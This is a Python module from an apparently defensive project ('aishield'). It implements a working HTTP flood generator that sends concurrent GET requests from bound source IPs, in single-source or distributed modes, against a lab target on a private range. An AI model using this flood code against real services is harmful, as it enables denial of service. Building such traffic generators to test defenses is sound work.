"""Controlled HTTP/UDP flood attack generator for ns-attacker (10.200.0.50..54)."""

from __future__ import annotations

import asyncio
import time
from collections.abc import Callable
from dataclasses import dataclass
from typing import Literal

import httpx

from aishield.logging_config import get_logger

logger = get_logger("aishield.scripts.launch_attack")

AttackMode = Literal["http-flood", "distributed-http", "udp-flood", "distributed-udp"]


@dataclass(slots=True, frozen=True)
class AttackSummary:
    """Execution summary returned by HTTP or UDP flood runners."""

    mode: str
    requests_sent: int
    succeeded: int
    failed: int
    elapsed_seconds: float


def resolve_source_ips(
    mode: AttackMode,
    default_pool: list[str],
    override_csv: str | None = None,
) -> list[str]:
    """Resolve source IPs for single-IP vs distributed flood modes."""
    if override_csv is not None:
        parsed = [item.strip() for item in override_csv.split(",") if item.strip()]
        if not parsed:
            raise ValueError("At least one source IP must be provided")
        return parsed

    if not default_pool:
        raise ValueError("At least one source IP must be configured in default_pool")

    if mode in ("http-flood", "udp-flood"):
        return [default_pool[0]]
    return list(default_pool)


async def run_http_flood(
    target_base_url: str,
    source_ips: list[str],
    duration_seconds: float = 10.0,
    concurrency: int = 20,
    timeout_seconds: float = 1.5,
    max_requests: int | None = None,
    bind_source: bool = True,
    transport_factory: Callable[[str], httpx.AsyncBaseTransport] | None = None,
) -> AttackSummary:
    """Launch concurrent GET /api/data requests distributed round-robin across source_ips."""
    if not source_ips:
        raise ValueError("source_ips must not be empty")
    if duration_seconds <= 0:
        raise ValueError("duration_seconds must be positive")
    if concurrency <= 0:
        raise ValueError("concurrency must be positive")
    if timeout_seconds <= 0:
        raise ValueError("timeout_seconds must be positive")
    if max_requests is not None and max_requests <= 0:
        raise ValueError("max_requests must be positive when specified")

    base = target_base_url.rstrip("/")
    timeout = httpx.Timeout(timeout_seconds)
    clients: list[httpx.AsyncClient] = []

    counter_lock = asyncio.Lock()
    dispatched = 0
    succeeded = 0
    failed = 0
    start = time.perf_counter()
    deadline = start

    async def worker(worker_id: int) -> None:
        nonlocal dispatched, succeeded, failed
        idx = worker_id
        while True:
            if time.perf_counter() >= deadline:
                break
            async with counter_lock:
                if max_requests is not None and dispatched >= max_requests:
                    break
                dispatched += 1
                client = clients[idx % len(clients)]
            idx += 1

            try:
                resp = await client.get(f"{base}/api/data")
                if 200 <= resp.status_code < 400:
                    async with counter_lock:
                        succeeded += 1
                else:
                    async with counter_lock:
                        failed += 1
            except httpx.HTTPError:
                async with counter_lock:
                    failed += 1

    try:
        for ip in source_ips:
            transport: httpx.AsyncBaseTransport | None = None
            if transport_factory is not None:
                transport = transport_factory(ip)
            elif bind_source:
                transport = httpx.AsyncHTTPTransport(local_address=ip)

            client = (
                httpx.AsyncClient(timeout=timeout, transport=transport)
                if transport is not None
                else httpx.AsyncClient(timeout=timeout)
            )
            clients.append(client)

        start = time.perf_counter()
        deadline = start + duration_seconds
        await asyncio.gather(*(worker(i) for i in range(concurrency)))
    finally:
        if clients:
            await asyncio.gather(
                *(client.aclose() for client in clients),
                return_exceptions=True,
            )

    elapsed = max(time.perf_counter() - start, 1e-6)
    return AttackSummary(
        mode="distributed-http" if len(source_ips) > 1 else "http-flood",
        requests_sent=dispatched,
        succeeded=succeeded,
        failed=failed,
        elapsed_seconds=elapsed,
    )
